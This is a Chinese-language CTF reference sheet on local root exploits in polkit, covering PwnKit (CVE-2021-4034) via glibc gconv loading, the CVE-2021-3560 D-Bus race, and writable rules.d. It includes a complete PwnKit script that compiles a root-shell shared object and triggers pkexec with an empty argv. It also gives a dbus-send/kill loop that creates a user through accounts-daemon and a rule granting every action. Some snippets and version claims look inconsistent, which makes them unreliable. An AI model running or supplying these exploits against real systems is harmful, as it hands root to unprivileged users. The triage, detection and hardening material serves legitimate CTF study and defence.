---
title: "CTF Pwn - polkit 认证绕过漏洞利用"
categories: ["pwn"]
topics:
  - "pkexec setuid 模型与 PwnKit（CVE-2021-4034）"
  - "argc==0 时 argv[1] 越界与 execve 语义"
  - "glibc gconv 加载链（GCONV_PATH/CHARSET）"
  - "polkitd D-Bus 接口与认证代理注册"
  - "CVE-2021-3560 竞态授权绕过"
  - "版本判定、复现环境与加固"
signals:
  - "/usr/bin/pkexec 带 setuid 位且 pkexec --version 为 0.105–0.120"
  - "dpkg -l policykit-1 显示 0.113–0.118"
  - "system bus 上 org.freedesktop.PolicyKit1 可枚举"
  - "pkaction 能列出 org.freedesktop.accounts.* 动作"
  - "进程环境里出现 GCONV_PATH / CHARSET 关键字"
  - "题目给出 pkexec 源码或 argc/argv 处理片段"
  - "容器内可执行 execve 且 argv 可置空"
load_when: "题目出现 pkexec、polkitd、PolicyKit1 D-Bus 接口或要求以普通用户取得 root 时加载本文"
---

# CTF Pwn - polkit 认证绕过漏洞利用

> **适用版本**：polkit 0.105–0.120（pkexec 自 2009 年引入，PwnKit 影响至 2022-01 修复）；CVE-2021-3560 影响 0.113–0.118（修复于 0.119）；glibc 2.27–2.35 的 gconv 行为一致
> **最后更新**：2026-12-13
> **覆盖**：pkexec setuid 与 argc==0 越界、gconv 任意库加载、polkitd D-Bus 认证代理、CVE-2021-3560 竞态、版本判定与复现环境
> **参考**：Qualys PwnKit 公告、polkit 官方仓库、NVD、pkexec(1)、dbus 项目
> 

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

- **看到 `/usr/bin/pkexec` 带 setuid 位（`-rwsr-xr-x root root`）**：说明存在「以 root 运行」的入口，PwnKit 的两个前提之一成立，剩下的是版本与 `argc==0` 的可构造性。
- **看到 `pkexec --version` 输出 `pkexec version 0.105`–`0.120`**：说明落在 PwnKit 影响区间（2009–2022 全版本），可直接进入利用流程。
- **看到 `dpkg -l policykit-1` 显示 `0.113`–`0.118`**：说明还额外落在 CVE-2021-3560 区间，可以先试竞态路线（不需要 setuid 越界）。
- **看到 system bus 上能列出 `org.freedesktop.PolicyKit1`**：说明 polkitd 在跑，`CheckAuthorization`/`RegisterAuthenticationAgent` 可用，考点可能在认证代理伪造而非内存破坏。
- **看到 `pkaction` 能列出 `org.freedesktop.accounts.user-administration` 等动作**：说明 accounts-daemon 与 polkit 联动可用，CVE-2021-3560 的利用目标存在。
- **看到题目给出 `pkexec.c` 或 `main(int argc, char *argv[])` 片段**：说明考点是参数越界，先找 `argc` 的边界检查与 `argv[1]` 的使用位置。
- **看到进程环境里出现 `GCONV_PATH`、`CHARSET`、`SHELL` 组合**：说明已在利用链中，glibc 会因 `CHARSET` 去加载 gconv 模块，这是提权的执行点。
- **看到 `/etc/polkit-1/rules.d/` 可写且 polkitd 版本 ≥0.106**：说明可投放 JS 规则直接放行任意 action，判据是 `ls -ld` 属主非 root 或权限含 `o+w`。
- **看到 `/etc/polkit-1/rules.d/` 可写**：说明不需要内存漏洞，写一条 `polkit.addRule` 返回 `YES` 即可让任意动作免认证，优先于 PwnKit。
- **看到容器内 `execve` 可用但 shell 无法把 argv 置空**：说明必须用 C/Python 直接调 `execve(path, [], env)`，`pkexec` 的正常调用方式永远触发不了漏洞。
- **看到 `pkexec` 存在但 `pkaction` 报 `Error enumerating actions`**：说明 polkitd 未运行，认证层不可用，只剩 PwnKit 本体可打。
- **看到 polkit 版本 ≥0.120 或发行版已 backport**：说明 `argc==0` 已被拒绝，转 CVE-2021-3560 或 rules 路线。
- **看到 `pkexec` 在但 `pkaction` 列不出 accounts 动作、`rules.d` 为空**：说明 polkit 被裁剪成最小安装，考点只会是 PwnKit 本体，不必找 D-Bus 面。
- **看到 `pkexec` 权限位是 `-rws` 但所在文件系统 `nosuid`**：说明 setuid 被忽略，判据是 `mount` 输出中该挂载含 `nosuid`，此时 PwnKit 无效。

决策树（看到 X → 下一步）：

- **pkexec 存在 + 版本 ≤0.120 + 能 `execve` 空 argv** → 直接走 PwnKit（Step 3）。
- **polkit 0.113–0.118 + accounts-daemon 在跑** → 先试 CVE-2021-3560 竞态，成功率依赖时间窗口而非内存布局。
- **`/etc/polkit-1/rules.d/` 或 `/usr/share/polkit-1/rules.d/` 可写** → 写规则文件，最简单，不需要漏洞。
- **能注册认证代理且目标动作的 `allow_any` 为 no** → 尝试代理伪造，看 polkitd 是否校验代理进程的 subject。
- **pkexec 存在但无 setuid** → 不是提权点，改找其他 SUID 或 sudo 配置。
- **系统无 polkit 但题目提到 D-Bus** → 考点在 dbus-daemon 的 policy 文件（`/usr/share/dbus-1/system.d/`）而非 polkit。
- **版本读不到** → `strings /usr/bin/pkexec | grep -m1 version` 或包管理器数据库交叉确认。
- **有 `pkaction` 无 `pkexec`** → 说明只有库与服务，提权入口缺失，改查 `sudo`、SUID 与规则目录可写性。

按序补测清单（命中即止）：

1. `ls -l /usr/bin/pkexec; pkexec --version`
2. `dpkg -l | grep -i polkit; rpm -qa | grep -i polkit`
3. `pkaction --verbose | head -40`
4. `busctl list --system | grep -i polkit; gdbus introspect --system -d org.freedesktop.PolicyKit1 -o /org/freedesktop/PolicyKit1/Authority`
5. `ls -ld /etc/polkit-1/rules.d /usr/share/polkit-1/rules.d`
6. `python3 -c 'import os; os.execve("/usr/bin/pkexec", [], {})'`（仅在授权环境下验证）

## 核心知识点

### pkexec 的 setuid 模型与调用约定

- `pkexec` 是 polkit 提供的 setuid-root 小工具，语义是「以另一个用户（默认 root）身份执行命令」，等价于 `sudo` 的轻量替代。
- 启动后依次做：解析参数（`--user`、`--keep-cwd`、`--disable-internal-agent`）、读取 `PKEXEC_UID`、构造 `PolkitSubject`（基于调用者 PID 与启动时间）、通过 D-Bus 调 `CheckAuthorization`，授权后 `setuid` 并 `execv` 目标程序。
- 真正的提权点是「授权后以 root exec」，因此任何能让 `CheckAuthorization` 返回 true、或让 exec 的目标/环境被劫持的路径都等价于 root。
- `pkexec` 会重置环境变量（`clearenv` 后重建 `PATH` 等），这是它被认为比 sudo 更安全的原因；PwnKit 恰恰是在 `clearenv` **之前**用到了 `argv[1]`。
- `PKEXEC_UID` 由 pkexec 自己设置给子进程，攻击者若能让它泄漏或伪造，会影响 polkit 对「谁在请求」的判定。
- `--disable-internal-agent` 关闭内置文本认证代理，在无 tty 环境（如反弹 shell）里常导致直接失败，CTF 中看到 `Error executing command as another user: Not authorized` 多半是这里。
- 目标程序通过 `g_find_program_in_path()` 解析，因此 `PATH` 在解析阶段可被影响——这是 PwnKit 之后仍值得关注的次级面。
- 认证请求会把调用者的 `pid` 与 `start-time` 打包成 `unix-process` subject，`start-time` 取自 `/proc/<pid>/stat` 第 22 字段；伪造或复用 PID 会被 polkitd 拒绝。
- 无 tty 时默认使用内置文本代理，`Not authorized` 与 `No authentication agent found` 是两种不同失败原因，别混为一谈。

### PwnKit 的根因：argc==0 与 argv[1] 越界

- 根因是 `pkexec.c` 的 `main()` 假设 `argc >= 1`，在 `argc == 0` 时直接读 `argv[1]`；而在 Linux 的栈布局里，`argv[]` 与 `envp[]` 是连续数组，`argv[1]` 正好落在 `envp[0]` 上。
- 于是攻击者可以把「第一个环境变量」当作「要执行的程序名」，并且这个字符串会被 `g_shell_parse_argv()` 解析成新的 argv，进入后续 exec 路径。
- `execve(path, argv, envp)` 允许 `argv` 为 `{NULL}`（即 `argc == 0`），这是 POSIX 允许但 shell 无法直接构造的调用形式，必须用 C 或 Python 的 `os.execve`。
- 该缺陷自 2009 年引入，影响 polkit 0.105–0.120；修复方式是在 `main()` 开头加 `if (argc < 1) return 1;` 并对 `argv[1]` 做空指针检查。
- 触发后 pkexec 会以 root 重新 exec，并保留部分环境变量（`PATH`、`CHARSET` 等），glibc 在 setuid 进程中仍会处理 `GCONV_PATH`/`CHARSET`，从而加载攻击者提供的 `.so`。
- 关键点：漏洞本身只是「argv 越界读」，真正的代码执行来自 glibc 的 gconv 加载机制，两者组合才构成完整利用。
- 判据：`python3 -c 'import os; os.execve("/usr/bin/pkexec", [], {})'` 若输出 `Cannot run program ...` 而非 `usage:`，说明 `argc==0` 已被接受（未修复）。
- 构造 `argc==0` 只能靠 `execve`/`fexecve`：`execvp`、`system`、`popen` 都会补上 `argv[0]`，无法触发。
- 公开利用一般先崩溃一次确认，再按 glibc 版本选择 `nss` 或 `sudoers` 内部结构作为落点；题目若给了 libc 版本可直接跳对应偏移。

```python
import os
# argc == 0：argv 传空列表，envp[0] 即成为 pkexec 眼中的 argv[1]
env = {
    "pwnkit.so:.": "",          # 占位，实际值由 execve 的 env 顺序决定
    "PATH": "GCONV_PATH=.",
    "SHELL": "pwnkit",
    "CHARSET": "PWNKIT",
}
os.execve("/usr/bin/pkexec", [], env)
```

### glibc gconv 加载链

- glibc 的字符集转换通过 `gconv` 模块完成，查找顺序受 `GCONV_PATH` 环境变量影响：`GCONV_PATH` 指定的目录会被优先搜索。
- `CHARSET` 指定目标字符集，`gconv-modules` 文件把字符集名映射到 `.so`；setuid 程序若未清理这两个变量，就会从攻击者目录加载共享库。
- 经典构造是把目录命名为 `GCONV_PATH=.`，使 `PATH=GCONV_PATH=.` 与 `GCONV_PATH` 变量同时成立，再让 `gconv-modules` 指向攻击者的 `.so`（路径可写成相对形式以适配工作目录）。
- 加载发生在 root 权限下，`.so` 的 `__attribute__((constructor))` 即可以 `uid=0` 执行任意代码。
- 该链不依赖内存破坏，属于「配置/环境驱动的库劫持」，因此在 PwnKit 修复后仍是独立考点（如 setuid 程序未清 `GCONV_PATH`）。
- 检测特征：进程树里出现 `pkexec` 且其 environ 含 `GCONV_PATH`；`strace -f -e trace=execve,openat` 能看到对 `gconv-modules` 的打开。
- 复现要点：`.so` 必须与目标 glibc 架构一致（`-fPIC -shared`），构造函数里直接 `setuid(0); execve("/bin/sh", ...)`。
- `gconv-modules` 里的模块路径可写相对形式，loader 会拼成 `<GCONV_PATH>/<module>` 且不规范化 `..`，因此 `.so` 放任意可写目录都能被加载。
- 若目标 glibc 已打「setuid 程序忽略 GCONV_PATH」补丁，改试 `CHARSET` + `gconv-modules.cache`，或退回 PwnKit 的 nss 路线。

```c
/* pwnkit.so：被 gconv 载入后以 root 执行 */
#include <unistd.h>
__attribute__((constructor)) void run(void) {
    setuid(0); setgid(0);
    char *a[] = {"/bin/sh", "-p", NULL};
    execve("/bin/sh", a, NULL);
}
/* 编译：gcc -shared -fPIC -o pwnkit.so pwnkit.c */
/* gconv-modules 内容：module PWNKIT// pwnkit.so 1 */
```

### polkitd 的 D-Bus 接口与认证代理

- 服务名 `org.freedesktop.PolicyKit1`，对象 `/org/freedesktop/PolicyKit1/Authority`，接口 `org.freedesktop.PolicyKit1.Authority`。
- 核心方法：`CheckAuthorization(subject, action_id, details, flags, cancellation_id)` 返回 `(is_authorized, is_challenge, details)`；`EnumerateActions(locale)`；`RegisterAuthenticationAgent(subject, locale, object_path)`；`UnregisterAuthenticationAgent`。
- `subject` 是 `(sa{sv})` 结构，`kind` 可取 `unix-process`（`pid` + `start-time`）、`unix-session`（`session-id`）、`system-bus-name`（`name`）；`start-time` 用于防 PID 复用，缺失或伪造会被拒。
- `flags` 里 `AllowUserInteraction=1` 才允许弹认证框；CTF 里常把它设为 0 观察是否直接 `is_authorized=true`。
- 认证代理是运行在会话里的进程，polkitd 通过它弹密码框；代理注册时绑定的 subject 决定「它替谁认证」，如果 polkitd 未严格校验，就可能出现「代理替别人认证」。
- 动作定义在 `/usr/share/polkit-1/actions/*.policy`，每个 action 有 `allow_any`/`allow_inactive`/`allow_active` 三个默认值与 `annotate` 提示；`pkaction --verbose` 可直接读。
- 规则文件 `/etc/polkit-1/rules.d/*.rules` 用 JS 写 `polkit.addRule(function(action, subject) { return polkit.Result.YES; })`，可写即等于任意提权。
- 判断 polkitd 是否真的在跑：`busctl status org.freedesktop.PolicyKit1` 或 `ps -ef | grep polkitd`。
- `details` 是 `a{ss}`，调用方可塞任意键值（`program`、`command_line` 等），部分 action 的规则会读这些字段做判断，属于「参数注入」面。
- `EnumerateActions` 结果里 `implicit_any` 为 true 表示该 action 默认对任何人放行，`pkaction --verbose` 中对应 `implicit any` 行，是最快的软目标筛选。

### CVE-2021-3560：D-Bus 竞态授权绕过

- 根因：polkitd 在 `CheckAuthorization` 里通过 `polkit_system_bus_name_get_creds_sync()` 向 dbus-daemon 查询调用者凭据，若调用者在查询返回前断开连接，该函数返回错误，调用方未正确处理，导致 `uid` 为空。
- 后果：后续授权判定把「无法确定用户」当成「无需认证」，于是任意本地用户可对 `org.freedesktop.accounts` 的 `CreateUser`/`SetPassword` 动作拿到授权。
- 利用手法：向 system bus 发 `accounts-daemon` 的方法调用，在「polkitd 查询凭据」的窗口内杀掉发送进程（`kill`），窗口约几毫秒，需要数百次重试。
- 典型链路：`CreateUser("pwn", "pwn")` → `SetPassword` 设密码 → `usermod -aG sudo pwn` 或直接 `su pwn` 后 `sudo`。
- 影响范围：polkit 0.113–0.118；修复于 0.119（2021-06），修复点是对凭据查询失败返回 `NULL` 时直接拒绝，而不是继续判定。
- 判据：目标 polkit 版本落在区间且 `accounts-daemon` 存在；`dbus-send` 可向 `org.freedesktop.Accounts` 发消息。
- CTF 里常把窗口放大（降低 polkitd 优先级、加 sleep 补丁），因此「重试 200 次」的脚本往往能稳定打通。
- 该路线完全不需要 setuid 二进制，也不需要内存破坏，属于「逻辑竞态」类，与 PwnKit 互为备选。

### 版本判定、复现环境与加固

| 目标特征 | 判定 | 首选动作 |
| --- | --- | --- |
| pkexec setuid + 版本 ≤0.120 | PwnKit 可打 | `execve` 空 argv + gconv |
| polkit 0.113–0.118 + accounts-daemon | CVE-2021-3560 可打 | 竞态重试创建用户 |
| `/etc/polkit-1/rules.d` 可写 | 配置缺陷 | 写 `polkit.Result.YES` 规则 |
| 认证代理可注册 | 代理伪造面 | 注册后对目标 action 触发认证 |
| pkexec 无 setuid | 非提权点 | 转 sudo/其他 SUID |

- 版本读取：`pkexec --version`、`dpkg -l policykit-1`、`rpm -q polkit`、`strings /usr/lib/polkit-1/polkitd | grep -m1 'polkitd version'`。
- 修复判据：polkit ≥0.120 且 `pkexec.c` 含 `argc < 1` 检查；0.119 起含凭据失败即拒的逻辑。
- 加固：去掉 pkexec 的 setuid（改用 `pkexec` 的 D-Bus 激活）、`chmod 0755 /usr/bin/pkexec`、限制 `GCONV_PATH` 在 setuid 环境中的生效、审计 `rules.d` 权限。
- 复现环境：Ubuntu 20.04（polkit 0.105）或 Debian 11（0.119）容器 + `gcc` + `python3`，注意容器内 pkexec 需保留 setuid（`docker run --privileged` 或 `--security-opt` 关闭 no-new-privileges）。

## 攻击链与解题流程

### Step 1 确认 pkexec 与 polkit 版本

**目的**：确定能否走 PwnKit，以及是否需要改走竞态路线。

**命令**：`ls -l /usr/bin/pkexec; pkexec --version; dpkg -l policykit-1 2>/dev/null | tail -2; ps -ef | grep -c '[p]olkitd'`

**失败分支**：`pkexec` 不存在时改查 `pkaction`/`busctl` 是否仍有 polkitd；版本读不到就用 `strings /usr/bin/pkexec | grep -i version` 或包数据库；两者都无线索则直接进入 Step 2 的行为测试。

### Step 2 行为验证（argc==0 是否被接受）

**目的**：用最小副作用确认漏洞存在，而不是只靠版本号猜测。

**命令**：`python3 -c 'import os; os.execve("/usr/bin/pkexec", [], {})' 2>&1 | head -3`，观察输出是 `usage:`（已修复/参数校验）还是 `Cannot run program`（进入了 argv[1] 解析）。

**失败分支**：Python 报 `TypeError`/`ValueError` 说明该版本不允许空 argv，改用 C 直接 `execve(path, (char*[]){NULL}, envp)`；若返回 `Not authorized` 说明已修复，转 Step 4 的竞态路线。

### Step 3 构造 gconv 载荷并触发

**目的**：把 argv 越界转成 root 代码执行，拿到 `uid=0` 的 shell。

**命令**：`gcc -shared -fPIC -o pwnkit.so pwnkit.c && mkdir -p 'GCONV_PATH=.' && printf 'module PWNKIT// %s/pwnkit.so 1\n' "$PWD" > 'GCONV_PATH=./gconv-modules' && python3 run.py`（`run.py` 用上面的 `os.execve` 片段）。

**失败分支**：没弹出 root shell 时先看 `strace -f -e trace=openat` 是否打开了 `gconv-modules`；未打开说明 `CHARSET` 未生效或 glibc 已忽略该变量，改试 `GCONV_PATH` 绝对路径；`.so` 架构不符会报 `cannot open shared object`，用 `file` 核对。

### Step 4 备选：CVE-2021-3560 竞态建号

**目的**：在 PwnKit 不可用（已修复或无法构造空 argv）时，用逻辑漏洞取得 root 等价权限。

**命令**：`for i in $(seq 1 300); do dbus-send --system --print-reply --dest=org.freedesktop.Accounts /org/freedesktop/Accounts org.freedesktop.Accounts.CreateUser string:pwn string:'pwn' int32:1 & pid=$!; sleep 0.005; kill -9 $pid 2>/dev/null; id pwn 2>/dev/null && break; done`

**失败分支**：300 次仍无用户说明窗口未命中或版本已修复 → 调整 `sleep` 到 1–10ms 区间重试；`accounts-daemon` 未运行则改打其他已注册 action；完全失败则回 Step 5 的配置路线。

### Step 5 验证与收敛

**目的**：确认拿到的确实是 root 且可复现，避免把「polkit 弹窗」当成成功。

**命令**：`id; cat /flag; sudo -l`；PwnKit 路线还应确认 `getuid()==0 && geteuid()==0`，竞态路线确认 `/etc/passwd` 新增用户且 `sudo` 组生效。

**失败分支**：`id` 仍是普通用户说明 `.so` 未被加载（回到 Step 3 查 `strace`）；拿到 root 但读不到 flag 说明在容器内，需检查挂载与 `capsh`；完全不可复现则保留 `strace` 与版本证据，改走 rules.d 配置路线。

## 常见变体与绕过

- **shell 无法构造空 argv**：`bash -c 'exec -a "" ...'` 仍会带 argv[0]；判据是 `pkexec` 输出 `usage:`，改用 Python `os.execve(path, [], env)` 或 C 的 `execve`。
- **glibc 忽略 `GCONV_PATH`**：部分发行版在 setuid 程序中禁用该变量；判据是 `strace` 看不到 `gconv-modules` 打开，改用 `CHARSET` + 绝对路径或 `LOCPATH` 变体。
- **`/usr/bin/pkexec` 无 setuid**：`ls -l` 显示 `-rwxr-xr-x`；判据是 `id` 不变，转 `sudo -l` 或其他 SUID。
- **polkit 已打 PwnKit 补丁但仍 ≤0.118**：`argc==0` 返回 `usage:`，但竞态仍可用；判据是 `pkexec --version` 与 `dpkg` 版本不一致（发行版 backport）。
- **`accounts-daemon` 未运行**：竞态目标不存在；判据是 `busctl list | grep Accounts` 为空，改打 `org.freedesktop.login1` 等其他 action。
- **认证代理需要图形会话**：无 X11 时 polkit 无法弹窗；判据是 `CheckAuthorization` 返回 `is_challenge=true` 但无代理，改用 `--disable-internal-agent` 观察是否直接拒绝。
- **只读 rootfs**：无法写 `gconv-modules`；判据是 `touch` 返回 `EROFS`，改用 `/tmp` 或 `/dev/shm` 作为工作目录并调整 `GCONV_PATH`。
- **AppArmor 限制 `execve` 路径**：`.so` 加载被拦；判据是 `dmesg` 有 `apparmor="DENIED"`，改把 `.so` 放到允许路径或换路线。
- **Seccomp 拦 `execve`**：`.so` 已加载但 `execve("/bin/sh")` 返回 `EPERM`；判据是 `grep Seccomp /proc/self/status` 为 2，改在构造函数里直接读 `/flag` 并写 stderr。
- **`/proc` 被限制导致进程自检失败**：`pkexec` 启动即退出；判据是 `ls /proc/self` 报错，改走不依赖 `/proc` 的 D-Bus 路线。
- **polkit 规则目录可写但规则不生效**：JS 语法错误或文件权限不为 644；判据是 `journalctl -u polkit` 报解析失败，修正后 `pkaction` 观察 `implicit any` 变化。

## 工具与脚本模板

- `pkexec --version`：读版本号，PwnKit 区间的第一判据。
- `dpkg -l policykit-1` / `rpm -q polkit`：拿到发行版补丁号，比上游版本更准。
- `ls -l /usr/bin/pkexec`：确认 setuid 位，`-rws` 才具备提权前提。
- `pkaction --verbose`：列出所有 action 与默认授权值，找 `allow_any=yes` 的软目标。
- `pkcheck --action-id <id> --process $$ -u`：单次查询某动作对当前进程是否授权。
- `busctl introspect --system org.freedesktop.PolicyKit1 /org/freedesktop/PolicyKit1/Authority`：列出 D-Bus 方法与签名。
- `gdbus call --system -d org.freedesktop.PolicyKit1 -o /org/freedesktop/PolicyKit1/Authority -m org.freedesktop.PolicyKit1.Authority.EnumerateActions ''`：手工调方法验证接口。
- `dbus-send --system --print-reply --dest=org.freedesktop.Accounts ...`：竞态路线的发送端。
- `strace -f -e trace=execve,openat -s 200 ./poc`：确认 `gconv-modules` 与 `pkexec` 的实际调用顺序。
- `pkaction --verbose --action-id org.freedesktop.policykit.exec`：打印该 action 默认授权与 `implicit any` 状态，决定走认证绕过还是 PwnKit。
- `journalctl -u polkit --since '-5 min' --no-pager`：竞态或规则投放后立刻看 polkitd 日志，是判断「窗口是否踩中」的最快手段。
- `gcc -shared -fPIC -o pwnkit.so pwnkit.c`：编译 gconv 载荷，注意与目标同架构。
- `file /usr/bin/pkexec`：确认 ELF 架构与位数，避免 32/64 位载荷错配。
- `journalctl -u polkit --no-pager | tail -50`：看规则解析与授权失败原因。

```bash
#!/bin/bash
# 依赖：gcc、python3。用途：PwnKit 最小复现（授权环境内使用）
set -e
WORK=$(mktemp -d); cd "$WORK"

cat > pwnkit.c <<'EOF'
#include <unistd.h>
__attribute__((constructor)) void run(void) {
    setuid(0); setgid(0);
    char *a[] = {"/bin/sh", "-p", NULL};
    execve("/bin/sh", a, NULL);
}
EOF
gcc -shared -fPIC -o pwnkit.so pwnkit.c

mkdir -p 'GCONV_PATH=.'
printf 'module PWNKIT// %s/pwnkit.so 1\n' "$WORK" > 'GCONV_PATH=./gconv-modules'

python3 - <<'PY'
import os
# envp[0] 会被 argc==0 的 pkexec 当作 argv[1]，顺序必须与 C 版 PoC 一致
envp = ["pwnkit.so:.", "PATH=GCONV_PATH=.", "SHELL=pwnkit", "CHARSET=PWNKIT"]
os.execve("/usr/bin/pkexec", [], envp)
PY
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| `pkexec` 直接输出 `usage:` | 已修复，`argc<1` 被拒绝 | 判为不可打，转 CVE-2021-3560 或 rules.d |
| Python `os.execve` 报参数错误 | 某些解释器不允许空 argv 列表 | 改用 C 的 `execve(path, (char*[]){NULL}, envp)` |
| 执行后没有 root shell | `.so` 未被 gconv 加载（路径/架构/变量被清） | `strace` 看 `gconv-modules` 是否被打开，核对 `file` 架构 |
| `GCONV_PATH` 不生效 | setuid 环境下 glibc 忽略该变量 | 改 `CHARSET` + 绝对路径 `gconv-modules`，或换 `LOCPATH` 变体 |
| 竞态 300 次无结果 | `sleep` 窗口不对或版本已修 | 在 1–10ms 区间扫 `sleep`，并用 `journalctl` 确认 polkitd 是否报凭据错误 |
| 认证代理注册被拒 | subject 的 `start-time` 不匹配或权限不足 | 从 `/proc/<pid>/stat` 读真实 start-time 后重试 |
| 规则文件写了但不生效 | JS 语法错或文件权限/路径不对 | `chmod 644`，`journalctl -u polkit` 看解析错误 |
| `pkexec` 在但 `pkaction` 报错 | polkitd 未运行或 D-Bus 地址不对 | 直接走 PwnKit，不依赖 polkitd |

验证判据（满足才算成立）：

- 验证：`id` 输出 `uid=0(root) gid=0(root)`，而不是仅 `euid=0`，才算真正提权。
- 验证：`ls -l /proc/self/exe` 的属主为 root 且进程属主为 root，才算跨过 setuid 边界。
- 验证：`strace` 中出现对攻击者 `gconv-modules` 的 `openat`，才能断言走的是 gconv 链而非其他路径。
- 验证：竞态路线中 `/etc/passwd` 出现新用户且 `su` 可登录，才算建号成功而非仅收到 D-Bus 回包。
- 验证：`cat /flag` 可读且内容非空，才算拿到题目目标而非仅拿到 shell。
- 验证：`/proc/self/status` 的 `Uid:` 行四个字段全为 0，才算彻底提权（只 euid=0 时该行不会全 0）。
- 验证：`strace -f -e trace=execve` 中出现 `execve("/bin/sh", ["/bin/sh", "-p"], ...)`，才算 `.so` 的构造函数真的执行了。

## 进阶方向

- 在 glibc 2.31 与 2.35 上分别测试 `GCONV_PATH` 在 setuid 进程中的生效条件，量化「哪些发行版真的清理了该变量」。
- 用 `execve` 空 argv 遍历其他 setuid 程序（`sudo`、`mount`、`su`），验证是否还有同类「假设 argc≥1」的缺陷。
- 复现 CVE-2021-3560 并测量窗口分布：固定 CPU 频率，统计 1000 次里成功次数与 `sleep` 的关系，得到可写进 PoC 的最佳参数。
- 分析 polkit 的 `RegisterAuthenticationAgent` 校验逻辑：构造伪造 subject 的代理，验证 polkitd 是否校验代理进程与 subject 的一致性。
- 研究 `.policy` 文件里 `allow_any`/`allow_active` 的组合语义，找出「无会话也能授权」的动作集合。
- 把 PwnKit 与 `pkexec` 的 `--user` 参数结合：验证能否以非 root 用户为目标做横向，而不是只提 root。
- 在授权靶机上对比补丁前后 `argv[1]` 的解析路径，用 `gdb` 在 `main` 断下看寄存器，把「读了哪个环境串」记录成可复用的定位方法。
- 把 PwnKit 链改写为只依赖 `/dev/shm` 的单文件载荷，验证在无 gcc、无 python 的极简容器里能否落地。

## 参考来源

- Qualys，PwnKit：Local Privilege Escalation in polkit's pkexec（CVE-2021-4034），https://www.qualys.com/2021/08/31/cve-2021-4034/pwnkit.txt （访问于 2026-12-13）
- NVD，CVE-2021-4034（pkexec 本地提权），https://nvd.nist.gov/vuln/detail/CVE-2021-4034 （访问于 2026-12-13）
- NVD，CVE-2021-3560（polkit 竞态授权绕过），https://nvd.nist.gov/vuln/detail/CVE-2021-3560 （访问于 2026-12-13）
- polkit 官方仓库（freedesktop GitLab），https://gitlab.freedesktop.org/polkit/polkit （访问于 2026-12-13）
- polkit 参考手册（D-Bus 接口与 action 定义），https://www.freedesktop.org/software/polkit/docs/latest/polkit.8.html （访问于 2026-12-13）
- pkexec(1) 手册页，https://man7.org/linux/man-pages/man1/pkexec.1.html （访问于 2026-12-13）
- berdav，CVE-2021-4034 PoC 仓库，https://github.com/berdav/CVE-2021-4034 （访问于 2026-12-13）
- dbus 项目仓库（system bus 与 policy 文件），https://gitlab.freedesktop.org/dbus/dbus （访问于 2026-12-13）
